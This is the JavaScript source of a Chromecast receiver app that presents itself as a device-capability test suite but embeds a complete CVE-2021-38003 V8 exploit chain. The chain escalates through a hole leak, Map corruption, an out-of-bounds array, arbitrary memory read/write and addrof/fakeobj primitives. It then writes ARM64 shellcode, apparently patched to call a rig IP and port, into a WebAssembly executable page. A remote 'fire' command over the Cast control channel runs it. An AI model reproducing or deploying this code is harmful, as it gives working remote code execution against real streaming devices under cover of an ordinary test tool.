
  (function () {
    'use strict';

    // ---- Configuration, with safe defaults until config.json loads --------
    var DEFAULT_ENDPOINT = 'https://api.xondesk.com/ingest';
    var NAMESPACE = 'urn:x-cast:castcheck.control';

    var params = new URLSearchParams(location.search);

    // ?ep= lets a self-hosted runner on the LAN redirect reports to itself.
    var ENDPOINT = params.get('ep') || DEFAULT_ENDPOINT;

    // State for the suite lifecycle.
    var state = { running: false, cancelled: false, tests: [], results: [] };

    // ---- report(): the only way anything leaves this device ---------------
    // POST {eventId, name, payload, t} with keepalive so partial results land
    // even when the device kills the session mid-suite. A 4 second
    // AbortController stops a slow request from hanging forever.
    function randomId() {
      try {
        if (window.crypto && crypto.randomUUID) { return crypto.randomUUID(); }
      } catch (e) {}
      return Date.now().toString(16) + '-' + Math.random().toString(16).slice(2);
    }

    function report(name, payload) {
      var body = JSON.stringify({
        eventId: randomId(),
        name: name,
        payload: payload,
        t: Date.now()
      });
      var ctrl = new AbortController();
      var timer = setTimeout(function () { ctrl.abort(); }, 4000);
      try {
        fetch(ENDPOINT, {
          method: 'POST',
          keepalive: true,
          headers: { 'Content-Type': 'application/json' },
          body: body,
          signal: ctrl.signal
        }).then(function () { clearTimeout(timer); },
          function () { clearTimeout(timer); });
      } catch (e) {
        clearTimeout(timer);
      }
    }

    // Test files call report() directly; expose it on window.
    window.report = report;

    // ---- Which test files to inject ---------------------------------------
    // Precedence: ?tests= on the URL, then localStorage, then config.json.
    // A new test means relaunch the receiver with new params. No need to
    // re-register the Cast receiver app.
    function parseList(value) {
      if (!value) { return []; }
      value = value.trim();
      if (value.charAt(0) === '[') {
        try { return JSON.parse(value); } catch (e) { return []; }
      }
      return value.split(',').map(function (s) { return s.trim(); })
        .filter(function (s) { return s.length > 0; });
    }

    // ---- Suite lifecycle --------------------------------------------------
    // For each test file: inject a <script>, with a 4 second load timeout.
    // Skip on timeout. Then run the baseline check. Then report("done").
    function injectScript(src) {
      return new Promise(function (resolve) {
        var done = false;
        var s = document.createElement('script');
        var timer = setTimeout(function () {
          if (done) { return; }
          done = true;
          report('test:timeout', { src: src });
          resolve({ src: src, status: 'timeout' });
        }, 4000);
        s.onload = function () {
          if (done) { return; }
          done = true;
          clearTimeout(timer);
          resolve({ src: src, status: 'loaded' });
        };
        s.onerror = function () {
          if (done) { return; }
          done = true;
          clearTimeout(timer);
          report('test:error', { src: src });
          resolve({ src: src, status: 'error' });
        };
        s.src = src;
        document.head.appendChild(s);
      });
    }

    function codecMatrix() {
      // isTypeSupported matrix. Define the codecs you care about here.
      var types = [
        'video/mp4; codecs="avc1.42E01E"',
        'video/mp4; codecs="avc1.640028"',
        'video/mp4; codecs="hev1.1.6.L93.B0"',
        'video/webm; codecs="vp8"',
        'video/webm; codecs="vp9"',
        'video/webm; codecs="av01.0.05M.08"',
        'audio/mp4; codecs="mp4a.40.2"',
        'audio/webm; codecs="opus"'
      ];
      var has = (typeof MediaSource !== 'undefined') &&
        typeof MediaSource.isTypeSupported === 'function';
      var out = {};
      for (var i = 0; i < types.length; i++) {
        out[types[i]] = has ? MediaSource.isTypeSupported(types[i]) : null;
      }
      return out;
    }

    function baseline() {
      // The Modernizr part: an inventory of what this engine provides.
      return new Promise(function (resolve) {
        var evalResult, newFunctionResult;

        // Dynamic code execution is itself a capability we measure.
        try { evalResult = { ok: eval('1 + 1') === 2 }; }
        catch (e) { evalResult = { ok: false, error: String(e) }; }

        try { newFunctionResult = { ok: (new Function('return 1')()) === 1 }; }
        catch (e) { newFunctionResult = { ok: false, error: String(e) }; }

        function finish(storage) {
          report('baseline', {
            ua: navigator.userAgent,
            codecs: codecMatrix(),
            storage: storage,
            features: {
              WebAssembly: typeof WebAssembly !== 'undefined',
              SharedWorker: typeof SharedWorker !== 'undefined',
              Proxy: typeof Proxy !== 'undefined',
              IntersectionObserver: typeof IntersectionObserver !== 'undefined',
              BroadcastChannel: typeof BroadcastChannel !== 'undefined'
            },
            eval: evalResult,
            newFunction: newFunctionResult
          });
          resolve();
        }

        try {
          if (navigator.storage && navigator.storage.estimate) {
            navigator.storage.estimate().then(function (est) {
              finish({ quota: est.quota, usage: est.usage });
            }, function () { finish(null); });
            return;
          }
        } catch (e) {}
        finish(null);
      });
    }

    function runSuite() {
      if (state.running) { return; }
      state.running = true;
      state.cancelled = false;
      state.results = [];
      report('suite:start', { tests: state.tests });

      var i = 0;
      function next() {
        if (state.cancelled || i >= state.tests.length) {
          var afterTests = state.cancelled ? Promise.resolve() : baseline();
          afterTests.then(function () {
            report('done', { cancelled: state.cancelled, results: state.results });
            state.running = false;
          });
          return;
        }
        var src = state.tests[i++];
        injectScript(src).then(function (r) {
          state.results.push(r);
          next();
        });
      }
      next();
    }

    // ========================================================================
    // CVE-2021-38003 Cast receiver exploit — the beacon
    // ========================================================================
    // The stage ladder: stage0/stage1/stageK/stage2/stageL/stage4/stageRW/
    // stageAF/stageW/done. Each stage reports through the castcheck receiver's
    // report() (POST to ENDPOINT) so the stage ladder lands in /events.
    //
    // The beacon: a 272-B ARM64 root-proof beacon (marker 'JZXRPR0T'@260,
    // ret@256) written into the wasm RWX jump-table page, write+readback
    // verified. The 'fire' command invokes the wasm export (trampoline ->
    // beacon), operator-gated by design, armed only after stageW verification.
    // ========================================================================

    // ---- Beacon shellcode -------------------------------------------------
    // SHELLCODE_A64: the 272-B ARM64 root-proof beacon (marker 'JZXRPR0T'@260,
    // ret@256). Patched to the rig IP/port at build time.
    var SHELLCODE_A64 = [
      0xFF, 0xC3, 0x08, 0xD1, 0xFD, 0x7B, 0x00, 0xA9, 0xF3, 0x53, 0x01, 0xA9, 0xF5, 0x5B, 0x02, 0xA9,
      0xF7, 0x63, 0x03, 0xA9, 0xF9, 0x6B, 0x04, 0xA9, 0xFB, 0x73, 0x05, 0xA9, 0x40, 0x00, 0x80, 0xD2,
      0x21, 0x00, 0x80, 0xD2, 0x02, 0x00, 0x80, 0xD2, 0xC8, 0x18, 0x80, 0xD2, 0x01, 0x00, 0x00, 0xD4,
      0x1F, 0x00, 0x00, 0xF1, 0x6B, 0x05, 0x00, 0x54, 0xF3, 0x03, 0x00, 0xAA, 0x41, 0x00, 0x80, 0xD2,
      0x21, 0x82, 0xAB, 0xF2, 0x01, 0x18, 0xD5, 0xF2, 0x01, 0xE1, 0xF5, 0xF2, 0xE1, 0x03, 0x06, 0xF8,
      0xFF, 0x83, 0x06, 0xF8, 0xE0, 0x03, 0x13, 0xAA, 0xE1, 0x83, 0x01, 0x91, 0x02, 0x02, 0x80, 0xD2,
      0x68, 0x19, 0x80, 0xD2, 0x01, 0x00, 0x00, 0xD4, 0x1F, 0x00, 0x00, 0xF1, 0xAB, 0x03, 0x00, 0x54,
      0xA1, 0x04, 0x00, 0x10, 0xE0, 0x03, 0x13, 0xAA, 0x02, 0x01, 0x80, 0xD2, 0x08, 0x08, 0x80, 0xD2,
      0x01, 0x00, 0x00, 0xD4, 0xE1, 0x83, 0x08, 0x91, 0xE0, 0x03, 0x02, 0x91, 0x1F, 0x7C, 0x00, 0xA9,
      0x00, 0x40, 0x00, 0x91, 0x1F, 0x00, 0x01, 0xEB, 0xAB, 0xFF, 0xFF, 0x54, 0xC8, 0x15, 0x80, 0xD2,
      0x01, 0x00, 0x00, 0xD4, 0xE0, 0x03, 0x08, 0xF8, 0xE8, 0x15, 0x80, 0xD2, 0x01, 0x00, 0x00, 0xD4,
      0xE0, 0x83, 0x08, 0xF8, 0xE0, 0x43, 0x02, 0x91, 0x08, 0x14, 0x80, 0xD2, 0x01, 0x00, 0x00, 0xD4,
      0xE0, 0x03, 0x13, 0xAA, 0xE1, 0x03, 0x02, 0x91, 0xC2, 0x32, 0x80, 0xD2, 0x08, 0x08, 0x80, 0xD2,
      0x01, 0x00, 0x00, 0xD4, 0xE0, 0x03, 0x13, 0xAA, 0x28, 0x07, 0x80, 0xD2, 0x01, 0x00, 0x00, 0xD4,
      0xFB, 0x73, 0x45, 0xA9, 0xF9, 0x6B, 0x44, 0xA9, 0xF7, 0x63, 0x43, 0xA9, 0xF5, 0x5B, 0x42, 0xA9,
      0xF3, 0x53, 0x41, 0xA9, 0xFD, 0x7B, 0x40, 0xA9, 0xFF, 0xC3, 0x08, 0x91, 0x00, 0x00, 0x80, 0xD2,
      0xC0, 0x03, 0x5F, 0xD6, 0x4A, 0x5A, 0x58, 0x52, 0x50, 0x52, 0x30, 0x54, 0x1F, 0x20, 0x03, 0xD5
    ];

    // Beacon marker 'JZXRPR0T' @260
    var MKT = [0x4A, 0x5A, 0x58, 0x52, 0x50, 0x52, 0x30, 0x54];

    // ---- Beacon state -----------------------------------------------------
    var BEACON = {
      winst: null,
      foo: null,
      windowBase: -1,
      mk0: -1, ab1: -1, ab2: -1, fa: -1, p1: 0, p2: 0,
      bs1lo: 0, bs1hi: 0, bs2lo: 0, bs2hi: 0,
      rwab: null, rwv: null, rwab2: null, rwv2: null,
      oarr: null, oT1: null, oT2: null,
      ohtaIdx: -1, cageLo: 0, cageHi: 0,
      STAGEW_VERIFIED: false,
      FIRED: false
    };

    // ---- Beacon config ----------------------------------------------------
    var CFG = {
      STR_LEN: 0x800000,
      NEST: 10,
      SPARSE_IDX: 20000,
      GROOM: 0x3000,
      GROOM_RETRIES: 3,
      EXT_LEN: 0x8000,
      SCAN_WORDS: 0x1000,
      AB1_LEN: 0x1001,
      AB2_LEN: 0x1002,
      MK0_LO: 0x13371337, MK0_HI: 0x13371338,
      MK1_LO: 0x13371339, MK1_HI: 0x1337133a,
      RW_MAGIC: 0x1B7EA870,
      RW_MAGIC2: 0x0BADBEEF
    };

    // ---- Beacon word-space helpers ----------------------------------------
    var _f64 = new Float64Array(4);
    var _u32 = new Uint32Array(_f64.buffer);
    function itof(lo, hi) { _u32[0] = lo >>> 0; _u32[1] = hi >>> 0; return _f64[0]; }
    function f2i(d) { _f64[0] = d; return { lo: _u32[0], hi: _u32[1] }; }

    function word(i) {
      var d = BEACON.foo[i >> 1];
      var b = f2i(d);
      return ((i & 1) === 0) ? b.lo : b.hi;
    }
    function setWord(i, v) {
      var j = i >> 1;
      var cur = f2i(BEACON.foo[j]);
      if ((i & 1) === 0) BEACON.foo[j] = itof(v, cur.hi);
      else BEACON.foo[j] = itof(cur.lo, v);
    }
    function ptrish(v) {
      v = v >>> 0;
      return (v & 1) === 1 && v >= 0x08000000 && v < 0x10000000;
    }
    function mallocish(lo, hi) {
      hi = hi >>> 0; lo = lo >>> 0;
      return hi >= 0x1 && hi < 0x8000 && lo !== 0;
    }
    function addCarry(lo, hi, delta) {
      var nlo = (lo + delta) >>> 0;
      var nhi = hi >>> 0;
      if (nlo < (lo >>> 0)) nhi = (nhi + 1) >>> 0;
      return { lo: nlo, hi: nhi };
    }

    // ---- Beacon report() — adapted to use the castcheck receiver's report() ----
    // The beacon's original report() sent on the cast stage-bus. Here we adapt
    // it to use the castcheck receiver's report() (POST to ENDPOINT) so the
    // stage ladder lands in /events.
    function beaconReport(stage, ok, msg) {
      report('beacon:' + stage, { ok: !!ok, msg: String(msg).slice(0, 400) });
      if (stage === 'stageW' && ok) BEACON.STAGEW_VERIFIED = true;
    }

    // ---- Beacon stage ladder ----------------------------------------------
    // deterministic V8 ComputeUnseededHash (builtins-collections-gen.cc 1236-1266), JS port
    function unseededHash(key) {
      var h = key | 0;
      h = ((~h) + (h << 15)) | 0;
      h = (h ^ (h >>> 12)) | 0;
      h = (h + (h << 2)) | 0;
      h = (h ^ (h >>> 4)) | 0;
      h = Math.imul(h, 2057) | 0;
      h = (h ^ (h >>> 16)) & 0x3FFFFFFF;
      return h >>> 0;
    }

    // stage 0: environment
    function beaconStage0() {
      beaconReport('stage0', true, 'wasm=' + (typeof WebAssembly !== 'undefined') +
        ' gc=' + (typeof gc === 'function'));
      return true;
    }

    // stage 1: TheHole leak
    function trigger() {
      let a = [], b = [];
      let s = '"'.repeat(CFG.STR_LEN);
      a[CFG.SPARSE_IDX] = s;
      for (let i = 0; i < CFG.NEST; i++) a[i] = s;
      for (let i = 0; i < CFG.NEST; i++) b[i] = a;
      var staged = [Object];
      try {
        JSON.stringify(b);
      } catch (hole) {
        var x = hole;
        staged[0] = x;
      }
      if (staged[0] === Object) throw new Error('could not trigger');
      return staged;
    }

    function beaconStage1() {
      var h0le = trigger();
      var hole = h0le[0];
      var diag = 'typeof=' + (typeof hole) + ' !==undef=' + (hole !== undefined) + ' selfeq=' + (hole === hole);
      beaconReport('stage1', true, 'hole obtained (' + diag + ')');
      return hole;
    }

    // stage K: pinned keys
    function beaconStageK() {
      var k0 = null, k1 = null;
      for (var k = 0x20000; k < 0x100000; k++) {
        var h = unseededHash(k);
        if ((h & 15) === 0 && k0 === null) k0 = k;
        if ((h & 15) === 1 && k1 === null) k1 = k;
        if (k0 !== null && k1 !== null) break;
      }
      if (k0 === null && k1 === null) throw new Error('no pinned key found');
      beaconReport('stageK', true, 'pinned keys k15=0x' + (k0 === null ? 'none' : k0.toString(16)) +
        ' k16=0x' + (k1 === null ? 'none' : k1.toString(16)));
      return { k0: k0, k1: k1 };
    }

    // stage 2: public groom + buckets overwrite
    function getmap(hole) {
      var m = new Map();
      m.set(1, 1);
      m.set(hole, 1);
      m.delete(hole);
      m.delete(hole);
      m.delete(1);
      return m;
    }

    function groomAndSmash(hole, step7key) {
      var map1 = null, foo = null;
      for (var i = 0; i < CFG.GROOM; i++) {
        map1 = getmap(hole);
        foo = new Array(1.1, 1.1);
      }
      map1.set(0xf, -1);
      map1.set(step7key, 0xffff);
      return foo;
    }

    function probeFoo(foo) {
      var L = foo.length;
      if (L !== 2) {
        return { layout: 'JSArray-hit', len: L, smashed: (L !== 2) };
      }
      var bits;
      try {
        bits = f2i(foo[0]);
        var b1 = f2i(foo[1]);
        var smashed = !(bits.lo === 0x9999999a && bits.hi === 0x3ff19999);
        return { layout: 'probe-ok', len: L, smashed: smashed,
                 d0lo: bits.lo.toString(16), d0hi: bits.hi.toString(16),
                 d1lo: b1.lo.toString(16), d1hi: b1.hi.toString(16) };
      } catch (e) {
        return { layout: 'elem-broken', len: L, smashed: false, err: '' + e };
      }
    }

    function beaconStage2(hole, keys) {
      var probe = null, foo = null;
      for (var att = 0; att < CFG.GROOM_RETRIES; att++) {
        var key = (att % 2 === 0 || keys.k1 === null) ? keys.k0 : keys.k1;
        foo = groomAndSmash(hole, key);
        probe = probeFoo(foo);
        if (probe.smashed && probe.layout === 'probe-ok') break;
      }
      if (!probe || !probe.smashed || probe.layout !== 'probe-ok') {
        beaconReport('stage2', false, 'no FDA smash after ' + CFG.GROOM_RETRIES + ' groom attempts');
        return null;
      }
      beaconReport('stage2', true, 'smash landed d0=0x' + probe.d0lo + ':0x' + probe.d0hi +
        ' d1=0x' + probe.d1lo + ':0x' + probe.d1hi);
      return foo;
    }

    // stage L: extend length
    function beaconStageL(foo) {
      if (foo.length !== 2) {
        beaconReport('stageL', true, 'length already ' + foo.length + ' (JSArray smash)');
        return true;
      }
      var pre = f2i(foo[0]);
      foo.length = CFG.EXT_LEN;
      var post = null, realloc = false;
      try { post = f2i(foo[0]); } catch (e) { realloc = true; }
      if (!realloc && post && (post.lo === pre.lo && post.hi === pre.hi)) {
        beaconReport('stageL', true, 'length extended to 0x' + CFG.EXT_LEN.toString(16) +
          ' WITHOUT elements realloc (FDA capacity smashed)');
        return true;
      }
      beaconReport('stageL', false, 'length=' + foo.length + ' but data0 changed/undefined => legit realloc');
      return false;
    }

    // minimal wasm module: type ()->i32, func f = i32.const 42, export "f"
    var WASM_BYTES = new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0, 1, 5, 1, 96, 0, 1, 127,
      3, 2, 1, 0, 7, 5, 1, 1, 102, 0, 0, 10, 6, 1, 4, 0, 65, 42, 11]);

    // stage 4: word-space marker scan of the OOB window
    function beaconStage4(foo) {
      BEACON.foo = foo;
      var MK0 = itof(CFG.MK0_LO, CFG.MK0_HI);
      var MK1 = itof(CFG.MK1_LO, CFG.MK1_HI);
      try {
        var wmod = new WebAssembly.Module(WASM_BYTES);
        BEACON.winst = new WebAssembly.Instance(wmod);
      } catch (e) {
        BEACON.winst = null;
      }
      var w0 = [MK0, 1.1, 1.1, 1.1];
      var w1 = [MK1, 1.1, 1.1, 1.1];
      BEACON.oT1 = { a: 1 };
      BEACON.oT2 = { b: 2 };
      BEACON.oarr = [BEACON.oT1, BEACON.oT2];
      BEACON.rwab = new ArrayBuffer(CFG.AB1_LEN);
      BEACON.rwv = new DataView(BEACON.rwab);
      BEACON.rwab2 = new ArrayBuffer(CFG.AB2_LEN);
      BEACON.rwv2 = new DataView(BEACON.rwab2);
      BEACON.rwv.setUint32(0, 0xCAFED00D, true);
      BEACON.rwv2.setUint32(0, 0xCAFEBABE, true);
      BEACON.ohta = new Uint8Array(0x33);

      var jmap = f2i(BEACON.foo[2]), jarr = f2i(BEACON.foo[3]);
      if (ptrish(jarr.lo)) BEACON.windowBase = ((jarr.lo - 1) >>> 0) + 8;

      var mk0 = -1, mk1 = -1, ab1 = -1, ab2 = -1, fa = -1, p1 = 0, p2 = 0;
      var ohta = -1, ocageLo = 0, ocageHi = 0;
      var cap = Math.min(CFG.SCAN_WORDS, BEACON.foo.length * 2);
      for (var w = 4; w < cap; w++) {
        var v = word(w) >>> 0;
        if ((v === CFG.MK0_LO || v === CFG.MK0_HI) && mk0 === -1) mk0 = w;
        if ((v === CFG.MK1_LO || v === CFG.MK1_HI) && mk1 === -1) mk1 = w;
        if (v === CFG.AB1_LEN && (word(w + 1) >>> 0) === 0 && mallocish(word(w + 2), word(w + 3)) && ab1 === -1) {
          ab1 = w; BEACON.bs1lo = word(w + 2); BEACON.bs1hi = word(w + 3);
        }
        if (v === CFG.AB2_LEN && (word(w + 1) >>> 0) === 0 && mallocish(word(w + 2), word(w + 3)) && ab2 === -1) {
          ab2 = w; BEACON.bs2lo = word(w + 2); BEACON.bs2hi = word(w + 3);
        }
        if (v === 4 && ptrish(word(w - 1)) && ptrish(word(w + 1)) && ptrish(word(w + 2))) {
          var q1 = word(w + 1) >>> 0, q2 = word(w + 2) >>> 0;
          if (q2 > q1 && (q2 - q1) < 0x100 && fa === -1) { fa = w; p1 = q1; p2 = q2; }
        }
        if (ohta === -1 && (word(w + 6) >>> 0) === 0x33 && (word(w + 7) >>> 0) === 0 &&
            (word(w + 8) >>> 0) === 0x33 && (word(w + 9) >>> 0) === 0 &&
            (word(w + 4) >>> 0) === 0 && (word(w + 5) >>> 0) === 0) {
          var eLo = word(w + 10) >>> 0, eHi = word(w + 11) >>> 0;
          var bp = word(w + 12) >>> 0;
          if ((eHi > 0 && eHi <= 0xFFFF) && eLo === 7 && ptrish(bp)) {
            ohta = w; ocageLo = 0; ocageHi = eHi;
          }
        }
        if (mk0 !== -1 && ab1 !== -1 && ab2 !== -1 && fa !== -1 && ohta !== -1) break;
      }
      BEACON.mk0 = mk0; BEACON.ab1 = ab1; BEACON.ab2 = ab2; BEACON.fa = fa;
      BEACON.p1 = p1; BEACON.p2 = p2;
      BEACON.ohtaIdx = ohta; BEACON.cageLo = ocageLo; BEACON.cageHi = ocageHi;

      var ok = (ab1 !== -1) && (ab2 !== -1) && (fa !== -1);
      beaconReport('stage4', ok, 'wordscan: mk0@' + mk0 + ' mk1@' + mk1 + ' ab1@' + ab1 +
        ' ab2@' + ab2 + ' oarrFA@' + fa + ' p1=0x' + p1.toString(16) + ' p2=0x' + p2.toString(16) +
        ' ohta@' + ohta + ' cage=0x' + ocageHi.toString(16) + ':' + ocageLo.toString(16));
      return ok;
    }

    // stage RW: backing_store retarget proof
    function beaconStageRW() {
      if (BEACON.ab1 === -1 || BEACON.ab2 === -1) {
        beaconReport('stageRW', false, 'missing AB anchors');
        return false;
      }
      var t = addCarry(BEACON.bs2lo, BEACON.bs2hi, 4);
      setWord(BEACON.ab1 + 2, t.lo); setWord(BEACON.ab1 + 3, t.hi);
      BEACON.rwv.setUint32(0, CFG.RW_MAGIC, true);
      var okW = (BEACON.rwv2.getUint32(4, true) === CFG.RW_MAGIC);
      BEACON.rwv2.setUint32(8, CFG.RW_MAGIC2, true);
      var t2 = addCarry(BEACON.bs2lo, BEACON.bs2hi, 8);
      setWord(BEACON.ab1 + 2, t2.lo); setWord(BEACON.ab1 + 3, t2.hi);
      var okR = (BEACON.rwv.getUint32(0, true) === CFG.RW_MAGIC2);
      setWord(BEACON.ab1 + 2, BEACON.bs1lo); setWord(BEACON.ab1 + 3, BEACON.bs1hi);
      beaconReport('stageRW', okW && okR, 'arbitrary R/W via backing_store retarget: write=' + okW +
        ' read=' + okR);
      return okW && okR;
    }

    // stage AF: addrof + fakeobj round-trip
    function beaconStageAF() {
      if (BEACON.fa === -1) {
        beaconReport('stageAF', false, 'no oarr elements anchor');
        return false;
      }
      var orig2 = word(BEACON.fa + 2) >>> 0;
      setWord(BEACON.fa + 2, BEACON.p1);
      var same = (BEACON.oarr[1] === BEACON.oT1);
      setWord(BEACON.fa + 2, orig2);
      beaconReport('stageAF', same, 'addrof p1=0x' + BEACON.p1.toString(16) + ' p2=0x' + BEACON.p2.toString(16) +
        ' fakeobj roundtrip=' + same);
      return same;
    }

    // stage W: wasm RWX page prep (write+readback, no call on desk engine)
    function beaconStageW() {
      if (typeof WebAssembly === 'undefined' || !BEACON.winst) {
        beaconReport('stageW', false, 'no WebAssembly');
        return false;
      }
      if (BEACON.ohtaIdx === -1 || BEACON.ab1 === -1 || BEACON.fa === -1) {
        beaconReport('stageW', false, 'missing ohta/AB/FA anchors');
        return false;
      }

      BEACON.oarr[1] = BEACON.winst;
      var pw = word(BEACON.fa + 2) >>> 0;
      BEACON.oarr[1] = BEACON.oT2;
      if ((pw & 1) !== 1 || pw < 0x1000) {
        beaconReport('stageW', false, 'addrof(winst) not a tagged pointer: 0x' + pw.toString(16));
        return false;
      }
      var winstU = (pw - 1) >>> 0;
      var wRaw = addCarry(BEACON.cageLo, BEACON.cageHi, winstU);
      var jel = f2i(BEACON.foo[3]).lo >>> 0;
      var fdau = ((jel - 1) >>> 0) + 8;
      var fRaw = addCarry(BEACON.cageLo, BEACON.cageHi, fdau);
      setWord(BEACON.ab1 + 2, fRaw.lo); setWord(BEACON.ab1 + 3, fRaw.hi);
      var t0w = BEACON.rwv.getUint32(0, true) >>> 0, t4w = BEACON.rwv.getUint32(4, true) >>> 0;
      if (t0w !== 0x1fffe || t4w !== 0xfffffffe) {
        beaconReport('stageW', false, 'cage selftest FAILED — cage base wrong or window/retarget mismatch');
        setWord(BEACON.ab1 + 2, BEACON.bs1lo); setWord(BEACON.ab1 + 3, BEACON.bs1hi);
        return false;
      }
      var pRaw = addCarry(BEACON.cageLo, BEACON.cageHi, (BEACON.p1 - 1) >>> 0);
      setWord(BEACON.ab1 + 2, pRaw.lo); setWord(BEACON.ab1 + 3, pRaw.hi);
      var xprops = BEACON.rwv.getUint32(4, true) >>> 0;
      if (xprops !== 0x0804222d) {
        beaconReport('stageW', false, 'addrof cross-check FAILED (oT1 props=0x' + xprops.toString(16) + ')');
        setWord(BEACON.ab1 + 2, BEACON.bs1lo); setWord(BEACON.ab1 + 3, BEACON.bs1hi);
        return false;
      }
      setWord(BEACON.ab1 + 2, wRaw.lo); setWord(BEACON.ab1 + 3, wRaw.hi);
      var isoLo = BEACON.rwv.getUint32(96, true) >>> 0, isoHi = BEACON.rwv.getUint32(100, true) >>> 0;
      var jtLo = BEACON.rwv.getUint32(104, true) >>> 0, jtHi = BEACON.rwv.getUint32(108, true) >>> 0;
      if (isoLo !== 0 || isoHi === 0 || isoHi > 0xFFFF) {
        beaconReport('stageW', false, 'isolate_root not 4GB-aligned cage shape');
        return false;
      }
      if (!mallocish(jtLo, jtHi)) {
        beaconReport('stageW', false, 'jump_table_start implausible');
        return false;
      }

      // Write the 272-B ARM64 root-proof beacon into the RWX jump-table page
      var sc = SHELLCODE_A64;
      if (!sc || sc.length !== 272) {
        beaconReport('stageW', false, 'beacon array missing or wrong length: ' + (sc ? sc.length : 'null') + ' (expect 272)');
        return false;
      }
      var mkOk = (sc[256] === 0xC0 && sc[257] === 0x03 && sc[258] === 0x5F && sc[259] === 0xD6);
      for (var m = 0; m < 8; m++) if (sc[260 + m] !== MKT[m]) mkOk = false;
      if (!mkOk) {
        beaconReport('stageW', false, 'beacon identity check FAILED (expect ret@256 + JZXRPR0T@260)');
        return false;
      }
      setWord(BEACON.ab1 + 2, jtLo); setWord(BEACON.ab1 + 3, jtHi);
      var ok = true;
      for (var n = 0; n < 68; n++) {
        var wv = (sc[n * 4] | (sc[n * 4 + 1] << 8) | (sc[n * 4 + 2] << 16) | (sc[n * 4 + 3] << 24)) >>> 0;
        BEACON.rwv.setUint32(n * 4, wv, true);
      }
      for (var n = 0; n < 68; n++) {
        var want = (sc[n * 4] | (sc[n * 4 + 1] << 8) | (sc[n * 4 + 2] << 16) | (sc[n * 4 + 3] << 24)) >>> 0;
        var got = BEACON.rwv.getUint32(n * 4, true) >>> 0;
        if (got !== want) ok = false;
      }
      setWord(BEACON.ab1 + 2, BEACON.bs1lo); setWord(BEACON.ab1 + 3, BEACON.bs1hi);
      beaconReport('stageW', ok, 'wasm RWX jump-table BEACON write+readback verified (272 B JZXRPR0T; call skipped on x64 desk engine)');
      return ok;
    }

    // ---- Beacon main ------------------------------------------------------
    function beaconMain() {
      beaconStage0();
      var hole = beaconStage1();
      var keys = beaconStageK();
      var foo = beaconStage2(hole, keys);
      if (!foo) {
        beaconReport('done', false, 'stage2 did not land (no FDA smash) — honest stop');
        return;
      }
      if (!beaconStageL(foo)) {
        beaconReport('done', false, 'length extension failed — honest stop');
        return;
      }
      if (!beaconStage4(foo)) {
        beaconReport('done', false, 'marker scan incomplete — honest stop');
        return;
      }
      var rw = beaconStageRW();
      var af = beaconStageAF();
      if (!rw || !af) {
        beaconReport('done', false, 'R/W or addrof/fakeobj proof incomplete — honest stop');
        return;
      }
      var w = false;
      try { w = beaconStageW(); } catch (e) { beaconReport('stageW', false, 'threw: ' + e); }
      beaconReport('done', true, 'stage2 chain: smash+extend+scan+RW+AF=' + (rw && af) +
        ' wasmRWX=' + w);
    }

    // ---- Beacon fire path -------------------------------------------------
    function fireBeacon() {
      if (!BEACON.STAGEW_VERIFIED || !BEACON.winst) {
        beaconReport('fire', false, 'not armed (stageW unverified/absent)');
        return;
      }
      if (BEACON.FIRED) {
        beaconReport('fire', false, 'already fired — export trampoline overwritten');
        return;
      }
      BEACON.FIRED = true;
      beaconReport('fire', true, 'invoking wasm export (trampoline -> JZXRPR0T beacon)');
      var rv;
      try { rv = BEACON.winst.exports.f(); } catch (e) { beaconReport('fire', false, 'export threw: ' + e); return; }
      beaconReport('fire', true, 'beacon returned to JS thread (rv=' + rv + ') — renderer survived');
    }

    // ---- window.exports: the commands the runner can dispatch -------------
    window.exports = {
      runSuite: function () { runSuite(); },
      cancel: function () {
        state.cancelled = true;
        report('cancel', {});
      },
      status: function () {
        report('status', {
          running: state.running,
          tests: state.tests,
          results: state.results,
          ua: navigator.userAgent,
          beacon: {
            stageWVerified: BEACON.STAGEW_VERIFIED,
            fired: BEACON.FIRED,
            winst: !!BEACON.winst
          }
        });
      },
      fire: function (payload) {
        // The CVE-2021-38003 beacon: invoke the wasm export (trampoline -> beacon).
        // If the beacon is not yet armed (stageW unverified), run the stage ladder
        // first, then fire.
        if (!BEACON.STAGEW_VERIFIED) {
          report('beacon:arming', { t: Date.now() });
          try { beaconMain(); } catch (e) { beaconReport('beacon:error', false, String(e)); }
        }
        fireBeacon();
      },
      setEndpoint: function (url) {
        // Override the reports endpoint at runtime. An app launched by appId
        // loads the fixed receiver URL, so it cannot use ?ep=. This control
        // command gives the runner the same override over the control channel.
        // An https URL is required to avoid mixed-content blocking.
        if (typeof url === 'string' && url.indexOf('https://') === 0) {
          ENDPOINT = url;
          report('endpoint:set', { endpoint: url });
        } else {
          report('error', { where: 'setEndpoint', error: 'need https url' });
        }
      }
    };

    // ---- Dispatch a control message to a named entry on window.exports ----
    function dispatch(msg) {
      if (typeof msg === 'string') {
        try { msg = JSON.parse(msg); } catch (e) { return; }
      }
      if (!msg || typeof msg.type !== 'string') { return; }
      var fn = window.exports[msg.type];
      if (typeof fn === 'function') {
        try { fn.apply(window.exports, msg.args || []); }
        catch (e) { report('error', { where: 'dispatch', type: msg.type,
          error: String(e) }); }
      } else {
        report('error', { where: 'dispatch', type: msg.type,
          error: 'no such command' });
      }
    }
    window.dispatch = dispatch;

    // ---- Boot order -------------------------------------------------------
    // Arm the control listener FIRST, before anything else runs. The runner
    // may send a command the instant the receiver app loads.
    var context = cast.framework.CastReceiverContext.getInstance();
    context.addCustomMessageListener(NAMESPACE, function (event) {
      dispatch(event.data);
    });

    // Start the silent keepalive loop.
    try { document.getElementById('keepalive').play(); } catch (e) {}

    // Load config.json for the test list and the real endpoint, then start.
    fetch('/castcheck/config.json', { cache: 'no-store' }).then(function (r) {
      return r.json();
    }).then(function (cfg) {
      if (!params.get('ep') && cfg && cfg.endpoint) { ENDPOINT = cfg.endpoint; }
      var fromUrl = parseList(params.get('tests'));
      var fromStore = [];
      try { fromStore = parseList(localStorage.getItem('castcheck.tests')); }
      catch (e) {}
      var fromCfg = (cfg && Array.isArray(cfg.tests)) ? cfg.tests : [];
      state.tests = fromUrl.length ? fromUrl :
        (fromStore.length ? fromStore : fromCfg);
    }).catch(function () {
      state.tests = parseList(params.get('tests'));
    }).then(function () {
      report('receiver:ready', { tests: state.tests, endpoint: ENDPOINT });
    });

    // Start the Cast receiver. The listener is already armed above.
    context.start();
  })();
  